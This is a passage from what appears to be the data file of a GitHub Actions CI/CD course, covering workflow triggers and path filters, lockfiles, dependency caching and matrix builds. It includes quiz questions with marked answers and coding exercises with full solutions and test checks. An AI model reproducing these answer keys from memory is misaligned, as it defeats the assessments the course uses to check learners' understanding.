            "Set `shell: bash` (or `defaults.run.shell`) to get pipefail so failures inside pipes are not hidden.",
          ],
          resources: [
            { title: "GitHub Docs: Workflow syntax", url: "https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax", note: "Reference for on, jobs, steps, defaults and shells" },
          ],
        },
      ],
      assessment: {
        passMark: 0.7,
        questions: [
          {
            type: "scenario",
            scenario: "A startup merges to main many times a day. Every merge builds an image, runs tests and deploys to staging. Production releases happen when the product lead approves a deployment in GitHub.",
            prompt: "Which practice does this describe most precisely?",
            options: [
              "Continuous deployment, because staging is deployed automatically on merge",
              "Continuous delivery, because releases to production need a person's approval",
              "Continuous integration only, because production is not part of the pipeline",
              "Trunk-based deployment, a separate practice from continuous delivery",
            ],
            answer: 1,
            feedback: [
              "Continuous deployment means production itself is released automatically. Here a person approves it.",
              "Correct. Every passing change is releasable and deployed to staging; a human decides when production gets it.",
              "Production is part of the pipeline here: it is gated by an approval, which is continuous delivery.",
              "Trunk-based development is a branching approach, not a release model, and it combines with delivery.",
            ],
            explain: "Delivery keeps every change releasable with a human release decision; deployment removes that decision.",
          },
          {
            type: "order",
            prompt: "Put these pipeline stages in the order that gives the fastest feedback for a typical web service.",
            items: ["Lint and format check", "Unit tests", "Build the container image", "Integration tests that run the built image against a database", "Deploy to staging", "Deploy to production"],
            explain: "Cheap, fast and frequently failing checks first; slow checks that need a built artifact later; deployments last.",
          },
          {
            type: "multi",
            prompt: "Which changes can leave a pull request waiting forever on a required status check? Select all that apply.",
            options: [
              "Renaming the job that produces the required check",
              "Adding a path filter that excludes every file the PR changes",
              "Adding a second, optional job that fails",
              "Making the required job finish faster by caching dependencies",
            ],
            answers: [0, 1],
            feedback: [
              "Correct. Checks are matched by name, so the old name is never reported again.",
              "Correct. A skipped workflow reports no checks, so the required one stays pending.",
              "An optional failing check is shown but does not block merging.",
              "Caching changes speed, not the check's name or whether it reports.",
            ],
            explain: "Required checks must be reported under the exact name configured in the branch rules.",
          },
          {
            type: "debug",
            prompt: "This step should fail when tests fail, but it always passes. Click the line that causes the problem.",
            language: "text",
            code: "- name: Test with log\n  run: npm test | tee test-output.log",
            answerLine: 2,
            fix: "  shell: bash\n  run: npm test | tee test-output.log",
            explain: "Without `shell: bash`, the step uses `bash -e {0}` without pipefail, so the pipeline's status is tee's success. Adding `shell: bash` turns on pipefail.",
          },
          {
            type: "single",
            prompt: "Two jobs in one workflow, `lint` and `test`, have no `needs` keys. How do they run?",
            options: [
              "In parallel, each on its own fresh runner",
              "One after another in the order they appear in the file",
              "In parallel on one shared runner, sharing node_modules",
              "Only `lint` runs; `test` waits until it is triggered manually",
            ],
            answer: 0,
            feedback: [
              "Correct. Independent jobs start together, each on a separate machine.",
              "File order does not create dependencies. Only needs does.",
              "Jobs never share a runner's filesystem automatically.",
              "All jobs run unless conditions or dependencies stop them.",
            ],
            explain: "Jobs are parallel and isolated by default; needs creates ordering.",
          },
          {
            type: "short",
            prompt: "Your team rebuilds the app separately for staging and production. Explain the risk and propose a better approach in two or three sentences.",
            modelAnswer: "Two builds of the same commit can differ because dependency ranges or base images resolve differently, so production may run code that was never tested. Build one artifact, identify it precisely by version or image digest, test it in staging and promote that same artifact to production, with environment-specific settings supplied as configuration.",
            keyPoints: ["Separate builds can differ even from the same commit", "Build once and identify the artifact precisely", "Promote the same artifact and inject configuration per environment"],
          },
        ],
      },
    },
    {
      id: "building-and-testing",
      title: "Building and testing automatically",
      summary: "Trigger workflows precisely, install dependencies reproducibly from lockfiles, cache them safely, and test across a matrix of versions with useful reports and artifacts.",
      lessons: [
        {
          id: "triggers-and-filters",
          title: "Triggers and filters: choosing when workflows run",
          objectives: [
            "Configure push, pull_request, workflow_dispatch and schedule triggers",
            "Predict whether a change triggers a workflow from its branch and path filters",
            "Avoid filter combinations that silently skip required checks",
          ],
          body: `A workflow that runs too rarely misses bugs; one that runs on everything wastes minutes and clutters pull requests. The \`on\` key is where you decide.

## The four triggers you will use most

\`\`\`yaml
on:
  push:
    branches: [main, "releases/**"]
    tags: ["v*.*.*"]
  pull_request:
    branches: [main]
    paths:
      - "src/**"
      - "package-lock.json"
      - "!src/**/*.md"
  workflow_dispatch:
    inputs:
      environment:
        description: "Where to run smoke tests"
        type: choice
        options: [staging, production]
        default: staging
  schedule:
    - cron: "30 2 * * 1-5"
\`\`\`

- **push** runs for commits pushed to matching branches or tags.
- **pull_request** runs for pull request activity. By default it reacts to the activity types \`opened\`, \`synchronize\` (new commits pushed to the PR) and \`reopened\`. Its \`branches\` filter matches the PR's **base** branch, the one you are merging into, not the head branch.
- **workflow_dispatch** adds a "Run workflow" button and accepts typed inputs (\`string\`, \`boolean\`, \`choice\`, \`number\`, \`environment\`), read as \`inputs.environment\`.
- **schedule** uses POSIX cron syntax, in **UTC** by default. \`30 2 * * 1-5\` means 02:30 UTC Monday to Friday. To use local time, add a \`timezone\` key beside \`cron\` with an IANA name, such as \`timezone: "Asia/Tokyo"\`. Where clocks change for daylight saving, a run set for a skipped hour moves to the next valid time. Scheduled runs use the latest commit on the default branch, can start late when GitHub is busy, and the shortest interval allowed is every five minutes. In public repositories, scheduled workflows are disabled automatically after 60 days without repository activity.

## How filters match

Filters use glob patterns:

| Pattern | Matches | Does not match |
|---|---|---|
| \`releases/*\` | \`releases/1.0\` | \`releases/1.0/hotfix\` |
| \`releases/**\` | \`releases/1.0/hotfix\` | \`release/1.0\` |
| \`src/**\` | \`src/app.js\`, \`src/lib/db.js\` | \`tests/app.test.js\` |
| \`*.md\` | \`README.md\` | \`docs/intro.md\` |

\`*\` matches any characters except \`/\`; \`**\` also crosses directories. A pattern starting with \`!\` excludes. **Order matters**: patterns are checked top to bottom, and the last one that matches a file decides. In the example, \`src/api/README.md\` matches \`src/**\` (included) and then \`!src/**/*.md\` (excluded), so on its own it does not trigger the workflow. A workflow runs if **at least one** changed file ends up included.

When an event has both \`branches\` and \`paths\`, **both** must be satisfied. A few more rules from the docs are worth memorising:

- You cannot use \`branches\` and \`branches-ignore\` for the same event; use \`!\` patterns instead. The same goes for \`paths\` and \`paths-ignore\`.
- If a \`push\` trigger defines only \`branches\`, pushing a tag will not run it, and the reverse.
- Path filters are not evaluated for pushes of tags.

## Misconception: "path filters are a free speed-up"

They are, until a required check depends on that workflow. As you saw in module 1, a skipped workflow reports nothing, and a required check waits forever. Safer patterns are to filter at the **job** level with \`if:\` conditions (GitHub documents that a job skipped by its \`if\` condition reports its status as success, so it does not block a merge), or to leave the required workflow unfiltered and keep it fast.

An \`if:\` condition cannot see the list of changed files, so a first job has to work it out. For a \`pull_request\` run, checkout fetches a merge commit whose first parent is the base branch:

\`\`\`yaml
jobs:
  changes:
    runs-on: ubuntu-latest
    outputs:
      code: \${{ steps.diff.outputs.code }}
    steps:
      - uses: actions/checkout@v7
        with:
          fetch-depth: 2
      - id: diff
        shell: bash
        run: |
          if git diff --quiet HEAD^1 HEAD -- . ':(exclude)docs' ':(exclude)*.md'; then
            echo "code=false" >> "$GITHUB_OUTPUT"
          else
            echo "code=true" >> "$GITHUB_OUTPUT"
          fi

  test:
    needs: changes
    if: needs.changes.outputs.code == 'true'
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - run: npm ci && npm test
\`\`\`

The filter names what is safe to **ignore**, here the \`docs\` folder and Markdown files. Any other change, including one to a test, \`package.json\` or a workflow file, runs the tests. A list of folders to include is riskier: forget one, and a broken change is skipped and can merge.

Module 3 explains \`needs\` and outputs. Make \`changes\` a required check as well as \`test\`: if \`changes\` fails, \`test\` is skipped, and a skipped job does not block a merge. If you require one summary job instead, use the version in the matrix lesson that allows for skipped tests.

## Try it: test your filters locally

You cannot run GitHub's matcher on your laptop, but you can list what a PR changes and reason about it:

\`\`\`bash
cd "$(mktemp -d)" && git init -q -b main demo && cd demo
git config user.email "you@example.com" && git config user.name "Example"
mkdir -p src/api && echo "x" > src/api/README.md && git add . && git commit -qm "base"
git switch -qc feature && echo "y" >> src/api/README.md && git commit -qam "docs"
git diff --name-only main...feature
# Output:
# src/api/README.md
\`\`\`

Feed that list through the filter rules by hand, or with the matcher you write in this lesson's exercise.`,
          keyTerms: [
            { term: "Trigger", definition: "The event under on that starts a workflow run." },
            { term: "Path filter", definition: "Glob patterns under paths that limit a workflow to changes in matching files." },
            { term: "Base branch", definition: "The branch a pull request will merge into; pull_request branch filters match it." },
          ],
          exercise: {
            type: "code",
            language: "javascript",
            title: "Will this push trigger the workflow?",
            prompt: "`globMatch(pattern, text)` is provided: it supports `*`, `**` and `?` like GitHub's filters.\n\n1. Write `included(patterns, value)`: walk the patterns in order. A pattern starting with `!` that matches (after removing the `!`) sets the result to `false`; any other matching pattern sets it to `true`. Start from `false` and return the final result.\n2. Write `shouldTrigger(filters, event)`. `filters` may have `branches` and/or `paths` arrays; `event` is `{ branch, files }`. A missing filter always passes. The branch filter passes if `included(filters.branches, event.branch)`. The paths filter passes if at least one file is included. Return `true` only if both pass.",
            starter: "function globMatch(p, s) {\n  if (p.length === 0) return s.length === 0;\n  if (p.startsWith(\"**\")) {\n    const rest = p.slice(2);\n    if (rest.startsWith(\"/\") && globMatch(rest.slice(1), s)) return true;\n    for (let i = 0; i <= s.length; i++) if (globMatch(rest, s.slice(i))) return true;\n    return false;\n  }\n  if (p[0] === \"*\") {\n    for (let i = 0; i <= s.length; i++) {\n      if (i > 0 && s[i - 1] === \"/\") break;\n      if (globMatch(p.slice(1), s.slice(i))) return true;\n    }\n    return false;\n  }\n  if (p[0] === \"?\") return s.length > 0 && s[0] !== \"/\" && globMatch(p.slice(1), s.slice(1));\n  return s.length > 0 && p[0] === s[0] && globMatch(p.slice(1), s.slice(1));\n}\n\nfunction included(patterns, value) {\n  // last matching pattern wins; \"!\" patterns exclude\n  return true;\n}\n\nfunction shouldTrigger(filters, event) {\n  return true;\n}",
            solution: "function globMatch(p, s) {\n  if (p.length === 0) return s.length === 0;\n  if (p.startsWith(\"**\")) {\n    const rest = p.slice(2);\n    if (rest.startsWith(\"/\") && globMatch(rest.slice(1), s)) return true;\n    for (let i = 0; i <= s.length; i++) if (globMatch(rest, s.slice(i))) return true;\n    return false;\n  }\n  if (p[0] === \"*\") {\n    for (let i = 0; i <= s.length; i++) {\n      if (i > 0 && s[i - 1] === \"/\") break;\n      if (globMatch(p.slice(1), s.slice(i))) return true;\n    }\n    return false;\n  }\n  if (p[0] === \"?\") return s.length > 0 && s[0] !== \"/\" && globMatch(p.slice(1), s.slice(1));\n  return s.length > 0 && p[0] === s[0] && globMatch(p.slice(1), s.slice(1));\n}\n\nfunction included(patterns, value) {\n  let result = false;\n  for (const pattern of patterns) {\n    if (pattern.startsWith(\"!\")) {\n      if (globMatch(pattern.slice(1), value)) result = false;\n    } else if (globMatch(pattern, value)) {\n      result = true;\n    }\n  }\n  return result;\n}\n\nfunction shouldTrigger(filters, event) {\n  const branchOk = !filters.branches || included(filters.branches, event.branch);\n  const pathsOk = !filters.paths || event.files.some((f) => included(filters.paths, f));\n  return branchOk && pathsOk;\n}",
            tests: [
              { name: "single star stops at a slash", check: "included(['releases/*'], 'releases/1.0') === true && included(['releases/*'], 'releases/1.0/hotfix') === false" },
              { name: "later negation excludes", check: "included(['src/**', '!src/**/*.md'], 'src/api/README.md') === false && included(['src/**', '!src/**/*.md'], 'src/api/server.js') === true" },
              { name: "positive after negation re-includes", check: "included(['!docs/**', 'docs/api/**'], 'docs/api/ref.md') === true" },
              { name: "an exclusion holds when later patterns do not match", check: "included(['src/**', '!src/gen/**', 'lib/**'], 'src/gen/a.js') === false" },
              { name: "only exclusions means nothing is included", check: "included(['!docs/**'], 'src/a.js') === false" },
              { name: "docs-only change does not trigger", check: "shouldTrigger({ branches: ['main'], paths: ['src/**'] }, { branch: 'main', files: ['docs/intro.md'] }) === false" },
              { name: "one included file is enough", check: "shouldTrigger({ paths: ['src/**'] }, { branch: 'feature/x', files: ['docs/intro.md', 'src/app.js'] }) === true" },
              { name: "both filters must pass", check: "shouldTrigger({ branches: ['main'], paths: ['src/**'] }, { branch: 'dev', files: ['src/app.js'] }) === false" },
              { name: "no filters always triggers", check: "shouldTrigger({}, { branch: 'anything', files: [] }) === true" },
            ],
            hints: ["In `included`, do not return early: a later pattern can override an earlier one.", "Use `Array.prototype.some` to check whether any file is included."],
          },
          check: [
            {
              type: "scenario",
              scenario: "A workflow has `on: pull_request: branches: [main]`. A developer opens a PR from `main` into `release/2.0`.",
              prompt: "Does the workflow run for this PR?",
              options: [
                "Yes, because the head branch of the pull request is main",
                "No, because the filter is matched against the base branch, release/2.0",
                "Yes, because pull_request filters match either the base or the head branch",
                "No, because pull_request triggers ignore branch filters entirely",
              ],
              answer: 1,
              feedback: [
                "The head branch is not what pull_request branch filters test.",
                "Correct. For pull_request, branches filters match the base branch the PR targets.",
                "Only the base branch is considered.",
                "Branch filters do apply to pull_request; they match the base branch.",
              ],
              explain: "pull_request branch filters describe where the code is going (the base), not where it came from.",
            },
            {
              type: "single",
              prompt: "A workflow has `schedule: - cron: \"0 9 * * *\"` and no `timezone` key. A teammate in Tokyo (UTC+9) expects it at 9:00 in the morning local time. When does it actually run?",
              options: [
                "At 09:00 in the time zone configured in the repository owner's profile",
                "At 09:00 in the time zone of the last person who edited the file",
                "Around 09:00 UTC, which is about 18:00 in Tokyo, possibly a little late",
                "Exactly 09:00 UTC, because scheduled runs are guaranteed to start on time",
              ],
              answer: 2,
              feedback: [
                "Schedules do not use the owner's time zone. Without a timezone key, cron times are UTC.",
                "Editor time zones play no role. Without a timezone key, cron times are UTC.",
                "Correct. Cron in Actions is UTC unless you set timezone, and scheduled runs can be delayed during busy periods.",
                "The time zone is right, but GitHub does not guarantee exact start times for scheduled runs.",
              ],
              explain: "Scheduled workflows use UTC by default and may start late under high load. Adding timezone: \"Asia/Tokyo\" beside cron gives 9:00 in Tokyo, but never rely on exact timing.",
            },
          ],
          takeaways: [
            "pull_request branch filters match the base branch; schedule cron times are UTC unless you set timezone.",
            "Within a filter list, the last matching pattern decides; with branches and paths both set, both must pass.",
            "A workflow skipped by filters reports no checks, which can block required checks; prefer job-level if conditions there.",
          ],
          resources: [
            { title: "GitHub Docs: Events that trigger workflows", url: "https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows", note: "Every event and its activity types" },
          ],
        },
        {
          id: "runtimes-and-lockfiles",
          title: "Reproducible installs: runtimes, lockfiles and hashes",
          objectives: [
            "Set up Node.js and Python versions explicitly in a workflow",
            "Explain why CI installs from a lockfile with npm ci or hash-checked pip",
            "Identify requirement lines that would fail pip's hash-checking mode",
          ],
          body: `"It passed yesterday and nobody changed anything" is the classic sign of an unreproducible build. Something did change: a dependency released a new version within your allowed range, or the runner image moved to a newer runtime. Reproducible CI pins both.

## Pin the runtime

Runner images come with preinstalled language versions, but they change over time. Declare the version you test against:

\`\`\`yaml
steps:
  - uses: actions/checkout@v7
  - uses: actions/setup-node@v7
    with:
      node-version-file: .nvmrc
  - run: npm ci
  - run: npm test
\`\`\`

\`node-version-file\` reads the version from the same \`.nvmrc\` that developers use locally, so CI and laptops agree. The Python equivalent is \`actions/setup-python@v7\` with \`python-version\` or \`python-version-file\` (for example \`.python-version\`).

## Lockfiles: the dependency snapshot

\`package.json\` usually holds **ranges** such as \`"express": "^4.19.0"\`, meaning "any compatible 4.x from 4.19.0". A **lockfile** (\`package-lock.json\`) records the exact version, download URL and integrity hash of every package, including transitive ones. Commit it.

In CI, use \`npm ci\`, not \`npm install\`:

| | \`npm install\` | \`npm ci\` |
|---|---|---|
| Reads | package.json, may update the lockfile | the lockfile, after checking it against package.json |
| Lockfile out of sync | rewrites it | fails with an error |
| Existing node_modules | updates it | deletes it first |

That failure is a feature: if someone edited \`package.json\` without updating the lockfile, CI tells them instead of quietly testing a different dependency tree.

The same idea exists in other ecosystems: Yarn's \`yarn install --immutable\`, pnpm's \`pnpm install --frozen-lockfile\` and uv's \`uv sync --locked\` all refuse to change the lockfile during an install. Whatever your tools, find the option that turns lockfile drift into an error and use it in CI.

Pin the machine too, when it matters. \`ubuntu-latest\` is a moving label that GitHub points at newer Ubuntu releases over time. If your build depends on system packages, use a specific image such as \`ubuntu-24.04\` and upgrade it deliberately in a pull request.

## Hash-checked Python installs

pip's equivalent is a fully pinned requirements file with hashes, often generated by a tool such as pip-tools (\`pip-compile --generate-hashes\`):

\`\`\`text
# requirements.txt (excerpt)
flask==3.1.0 \\
    --hash=sha256:<hash-from-the-generated-file>
\`\`\`

Install it with \`python -m pip install --require-hashes -r requirements.txt\`. In hash-checking mode, pip refuses any requirement that is not pinned with \`==\` and does not carry a hash, and refuses any download whose hash does not match. That protects you against both drift and a tampered package. (Copy hashes from the generated file; never type them by hand.)

## Misconception: "a lockfile freezes my dependencies forever"

A lockfile freezes them **until you deliberately update it**. Updates still happen, but as reviewed pull requests that change the lockfile, ideally opened by Dependabot (module 3) and tested by CI like any other change. The goal is not "never update"; it is "never update by accident".

## Try it: watch npm ci refuse to guess

In a sandbox with no lockfile, \`npm ci\` exits with an error rather than inventing a dependency tree:

\`\`\`bash
cd "$(mktemp -d)"
echo '{"name":"demo","version":"1.0.0"}' > package.json
npm ci >/dev/null 2>&1; echo "exit code: $?"
# Output:
# exit code: 1
\`\`\`

Run \`npm install\` once (it creates \`package-lock.json\`), and \`npm ci\` then succeeds. Python's standard library can show you the kind of hash pip checks:

\`\`\`python
import hashlib
print(hashlib.sha256(b"example package bytes").hexdigest()[:16])
# Output:
# 07531963baeda377
\`\`\`

Change one byte of input and the hash changes completely, which is why a mismatch reliably detects a different file.`,
          keyTerms: [
            { term: "Lockfile", definition: "A generated file recording the exact resolved version and integrity hash of every dependency." },
            { term: "npm ci", definition: "Clean install from package-lock.json that fails if the lockfile and package.json disagree." },
            { term: "Hash-checking mode", definition: "pip mode, enabled by --require-hashes, that only installs pinned requirements whose downloads match listed hashes." },
          ],
          exercise: {
            type: "code",
            language: "python",
            title: "Find requirements that break --require-hashes",
            prompt: "Write `hash_mode_problems(lines)`. Each item in `lines` is one requirement written on a single line, such as `\"flask==3.1.0 --hash=sha256:abc\"`. Ignore blank lines and lines starting with `#`. Return the package names (the text before any of `=`, `<`, `>`, `~`, `!` or a space) of requirements that are **not** pinned with `==` or that have **no** `--hash=sha256:` option, in the order they appear. An `==` inside an environment marker, the condition after a `;`, is not a pin.",
            starter: "def hash_mode_problems(lines):\n    problems = []\n    return problems\n",
            solution: "def package_name(line):\n    name = \"\"\n    for ch in line:\n        if ch in \"=<>~! \":\n            break\n        name += ch\n    return name\n\n\ndef hash_mode_problems(lines):\n    problems = []\n    for raw in lines:\n        line = raw.strip()\n        if not line or line.startswith(\"#\"):\n            continue\n        pinned = \"==\" in line.split(\";\")[0]\n        hashed = \"--hash=sha256:\" in line\n        if not (pinned and hashed):\n            problems.append(package_name(line))\n    return problems\n",
            tests: [
              { name: "fully pinned and hashed passes", check: "hash_mode_problems(['flask==3.1.0 --hash=sha256:aa11']) == []" },
              { name: "range is flagged", check: "hash_mode_problems(['requests>=2.31 --hash=sha256:bb22']) == ['requests']" },
              { name: "missing hash is flagged", check: "hash_mode_problems(['pytest==8.3.3']) == ['pytest']" },
              { name: "comments and blanks ignored, order kept", check: "hash_mode_problems(['# tools', '', 'black~=24.0', 'flask==3.1.0 --hash=sha256:aa11', 'click']) == ['black', 'click']" },
              { name: "a hash does not excuse a loose version", check: "hash_mode_problems(['black~=24.0 --hash=sha256:cc33']) == ['black']" },
              { name: "== in a marker is not a pin", check: "hash_mode_problems(['requests>=2.31 ; python_version == \"3.12\" --hash=sha256:dd44']) == ['requests']" },
            ],
            hints: ["Strip each line, skip empty ones and comments, then test for both substrings. Look for `==` only before any `;`.", "Build the name character by character until you hit one of the separator characters."],
          },
          check: [
            {
              type: "scenario",
              scenario: "A developer added a new package to package.json by hand and pushed without running npm install. CI runs `npm ci`.",
              prompt: "What happens in CI?",
              options: [
                "npm ci installs the new package and updates the lockfile for the next run",
                "npm ci fails because package.json and package-lock.json are out of sync",
                "npm ci ignores package.json and installs the old lockfile without complaint",
                "npm ci succeeds, but only if node_modules was cached from an earlier run",
              ],
              answer: 1,
              feedback: [
                "That is npm install's behaviour. npm ci never rewrites the lockfile.",
                "Correct. npm ci requires the lockfile to match package.json and stops with an error when it does not.",
                "npm ci checks that the two files agree; it does not silently ignore the mismatch.",
                "npm ci deletes node_modules before installing, so a cache of it would not help.",
              ],
              explain: "npm ci makes drift visible: CI fails until the lockfile is regenerated and committed.",
            },
            {
              type: "single",
              prompt: "Why does `setup-node` with `node-version-file: .nvmrc` improve reproducibility?",
              options: [
                "It downloads Node.js from a mirror that never changes",
                "CI and local machines read the same pinned version from one file",
                "It installs the newest Node.js release on every run automatically",
                "It removes the need for a lockfile in Node.js projects",
              ],
              answer: 1,
              feedback: [
                "The source of the download is not the point; the pinned version is.",
                "Correct. One file is the single source of truth for the runtime version.",
                "Always installing the newest release is the opposite of reproducible.",
                "The runtime version and dependency versions are separate concerns; you still need the lockfile.",
              ],
              explain: "Pin the runtime in a file both humans and CI read, and pin dependencies in a lockfile.",
            },
          ],
          takeaways: [
            "Pin the runtime version explicitly, ideally from the same file developers use locally.",
            "Commit lockfiles and install with npm ci or pip --require-hashes so drift fails loudly.",
            "Update dependencies through reviewed pull requests, not by accident during a build.",
          ],
          resources: [
            { title: "npm Docs: npm ci", url: "https://docs.npmjs.com/cli/commands/npm-ci", note: "Clean installs from the lockfile" },
            { title: "pip documentation: Secure installs", url: "https://pip.pypa.io/en/stable/topics/secure-installs/", note: "Hash-checking mode explained" },
          ],
        },
        {
          id: "caching-dependencies",
          title: "Caching dependencies without caching bugs",
          objectives: [
            "Configure dependency caching with setup actions and actions/cache",
            "Explain how cache keys, restore keys and cache-hit work",
            "Choose what to cache and what never to cache",
          ],
          body: `Downloading the same dependencies on every run wastes minutes. Caching saves the package manager's download cache between runs. Done well, it is invisible. Done badly, it makes CI pass with dependencies that no longer match your lockfile.

## The easy way: setup actions

\`setup-node\` and \`setup-python\` can cache the package manager's download directory for you:

\`\`\`yaml
- uses: actions/setup-node@v7
  with:
    node-version: 22
    cache: npm
- run: npm ci
\`\`\`

The action builds a cache key from the runner OS and a hash of your lockfile, restores the npm cache (\`~/.npm\`) if a matching one exists, and saves it at the end of the job. \`npm ci\` still runs and still verifies everything against the lockfile; it just downloads less.

## The general tool: actions/cache

\`\`\`yaml
- uses: actions/cache@v6
  id: pip-cache
  with:
    path: ~/.cache/pip
    key: pip-\${{ runner.os }}-\${{ hashFiles('requirements.txt') }}
    restore-keys: |
      pip-\${{ runner.os }}-
- run: echo "exact hit? \${{ steps.pip-cache.outputs.cache-hit }}"
\`\`\`

How restoring works:

1. If a cache with exactly \`key\` exists, it is restored and the output \`cache-hit\` is \`true\`.
2. Otherwise each entry in \`restore-keys\` is tried in order as a **prefix**. If several caches start with that prefix, the most recently created one wins. \`cache-hit\` is \`false\`, because this is a partial match.
3. If nothing matches, the job continues with no cache, and \`cache-hit\` is an empty string. So test for \`!= 'true'\`, not \`== 'false'\`.

When the job succeeds and there was no exact hit, the action saves a new cache under \`key\`. Caches are **immutable**: an existing key is never overwritten, which is why the key must change whenever the content should. \`hashFiles('requirements.txt')\` does exactly that: edit the file and the key changes.

Caches are also scoped. A run can restore caches created on its own branch and on the default branch (pull requests can also use their base branch's), but not caches from unrelated feature branches. Caches not used for a week are evicted, and a repository has a total size limit (10 GB by default), after which the least recently used are removed.

## What to cache, and what not to

- **Cache** download caches: \`~/.npm\`, \`~/.cache/pip\`. They are keyed by content and verified on install.
- **Avoid caching \`node_modules\`** directly. It depends on the OS and Node version, and restoring a stale one from a restore key can hide a broken lockfile.
- **Never cache secrets** or anything containing credentials. Pull request workflows can read caches, and anyone with read access can see cache contents through the workflow.

## Misconception: "a restore-key hit means my dependencies are up to date"

A restore-key match is an **older** cache by design. It is a head start, not an answer. Your install step (\`npm ci\`, \`pip install\`) must still run and reconcile the cache against the lockfile. If you skip installing when \`cache-hit\` is false, you are testing with stale packages.

## Try it: a key changes with the lockfile

\`\`\`bash
cd "$(mktemp -d)"
printf 'flask==3.1.0\\n' > requirements.txt
shasum -a 256 requirements.txt | cut -c1-12
printf 'flask==3.1.1\\n' > requirements.txt
shasum -a 256 requirements.txt | cut -c1-12
# Output:
# bf1a0a60ff6c
# 0917088c8607
\`\`\`

On Linux the command is \`sha256sum\`; macOS ships \`shasum -a 256\`. \`hashFiles\` computes its own SHA-256 over the matched files, so its value differs from these, but the principle is identical: change the lockfile, get a new key.`,
          keyTerms: [
            { term: "Cache key", definition: "The exact identifier a cache is saved under; usually includes a lockfile hash." },
            { term: "Restore key", definition: "A prefix used to find an older, partially matching cache when the exact key is missing." },
            { term: "cache-hit", definition: "Output of actions/cache that is true only when the exact key was restored." },
          ],
          exercise: {
            type: "code",
            language: "javascript",
            title: "Resolve a cache key",
            prompt: "Write `restoreCache(key, restoreKeys, caches)`. `caches` is an array of `{ key, created }` where `created` is a number (bigger means newer).\n\n- If a cache's key equals `key`, return `{ cacheHit: true, matchedKey: key }`.\n- Otherwise, for each prefix in `restoreKeys` in order, find caches whose key starts with that prefix. If there are any, return `{ cacheHit: false, matchedKey: <key of the newest one> }`.\n- If nothing matches, return `{ cacheHit: false, matchedKey: null }`.",
            starter: "function restoreCache(key, restoreKeys, caches) {\n  return { cacheHit: false, matchedKey: null };\n}",
            solution: "function restoreCache(key, restoreKeys, caches) {\n  if (caches.some((c) => c.key === key)) return { cacheHit: true, matchedKey: key };\n  for (const prefix of restoreKeys) {\n    const matches = caches.filter((c) => c.key.startsWith(prefix));\n    if (matches.length > 0) {\n      let newest = matches[0];\n      for (const m of matches) if (m.created > newest.created) newest = m;\n      return { cacheHit: false, matchedKey: newest.key };\n    }\n  }\n  return { cacheHit: false, matchedKey: null };\n}",
            tests: [
              { name: "exact key is a hit", check: "(r => r.cacheHit === true && r.matchedKey === 'npm-Linux-abc')(restoreCache('npm-Linux-abc', ['npm-Linux-'], [{key:'npm-Linux-abc',created:1},{key:'npm-Linux-zzz',created:9}]))" },
              { name: "prefix picks the newest", check: "(r => r.cacheHit === false && r.matchedKey === 'npm-Linux-old2')(restoreCache('npm-Linux-new', ['npm-Linux-'], [{key:'npm-Linux-old1',created:1},{key:'npm-Linux-old2',created:5},{key:'npm-macOS-x',created:9}]))" },
              { name: "restore keys are tried in order", check: "restoreCache('pip-Linux-3.13-h2', ['pip-Linux-3.13-', 'pip-Linux-'], [{key:'pip-Linux-3.12-h1',created:9},{key:'pip-Linux-3.13-h1',created:2}]).matchedKey === 'pip-Linux-3.13-h1'" },
              { name: "nothing matches", check: "(r => r.cacheHit === false && r.matchedKey === null)(restoreCache('a', ['b-'], [{key:'c',created:1}]))" },
              { name: "newest wins even when it is listed first", check: "restoreCache('npm-Linux-new', ['npm-Linux-'], [{key:'npm-Linux-a',created:5},{key:'npm-Linux-b',created:1}]).matchedKey === 'npm-Linux-a'" },
              { name: "a restore key matches only at the start of a key", check: "restoreCache('npm-Linux-new', ['npm-Linux-'], [{key:'old-npm-Linux-a',created:5}]).matchedKey === null" },
            ],
            hints: ["Check for an exact match before looking at restore keys.", "Return as soon as one prefix has matches; later prefixes are only fallbacks."],
          },
          check: [
            {
              type: "debug",
              prompt: "This job sometimes tests with outdated dependencies after the lockfile changes. Click the line that causes it.",
              language: "text",
              code: "- uses: actions/cache@v6\n  id: deps\n  with:\n    path: node_modules\n    key: modules-${{ runner.os }}\n- run: npm ci\n  if: steps.deps.outputs.cache-hit != 'true'",
              answerLine: 5,
              fix: "    key: modules-${{ runner.os }}-${{ hashFiles('package-lock.json') }}",
              explain: "The key never changes when the lockfile changes, so after the first run every run gets an exact hit on an old node_modules and skips npm ci. Include a lockfile hash in the key; better still, cache ~/.npm and always run npm ci.",
            },
            {
              type: "single",
              prompt: "A cache was restored through a `restore-keys` prefix. What is the value of the `cache-hit` output?",
              options: [
                "true, because some cache was restored successfully",
                "false, because only an exact key match counts as a hit",
                "partial, a third value used for prefix matches",
                "empty, because restore keys never set any outputs",
              ],
              answer: 1,
              feedback: [
                "A restore happened, but cache-hit specifically reports an exact key match.",
                "Correct. cache-hit is true only when the primary key matched exactly.",
                "There is no value called partial. A prefix match reports false, and a complete miss leaves the output empty.",
                "The output is set; it is false for a restore-key match.",
              ],
              explain: "A prefix match restores an older cache and reports cache-hit as false, so install steps must still run.",
            },
          ],
          takeaways: [
            "Key caches on a hash of the lockfile so the key changes when dependencies change.",
            "Restore keys give a head start from an older cache; cache-hit is true only for an exact match.",
            "Cache package-manager download directories, always run the install step, and never cache secrets.",
          ],
          resources: [
            { title: "GitHub Docs: Dependency caching reference", url: "https://docs.github.com/en/actions/reference/workflows-and-actions/dependency-caching", note: "Keys, matching, scope and limits" },
          ],
        },
        {
          id: "matrix-builds-and-artifacts",
          title: "Matrix builds, test reports and artifacts",
          objectives: [
            "Expand a strategy matrix including include and exclude entries",
            "Choose between fail-fast and fail-fast: false for a matrix",
            "Upload test reports and coverage as artifacts and summaries",
          ],
          body: `Your library claims to support Node.js 22 and 24 on Linux and Windows. A **matrix** turns that claim into evidence by running the same job for every combination.

## A matrix with include and exclude

\`\`\`yaml
jobs:
  test:
    runs-on: \${{ matrix.os }}
    strategy:
      fail-fast: false
      max-parallel: 4
      matrix:
        os: [ubuntu-latest, windows-latest]
        node: [22, 24]
        exclude:
          - os: windows-latest
            node: 22
        include:
          - os: ubuntu-latest
            node: 24
            coverage: true
          - os: macos-latest
            node: 24
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with:
          node-version: \${{ matrix.node }}
          cache: npm
      - run: npm ci
      - run: npm test
      - if: matrix.coverage
        run: npm run coverage
\`\`\`

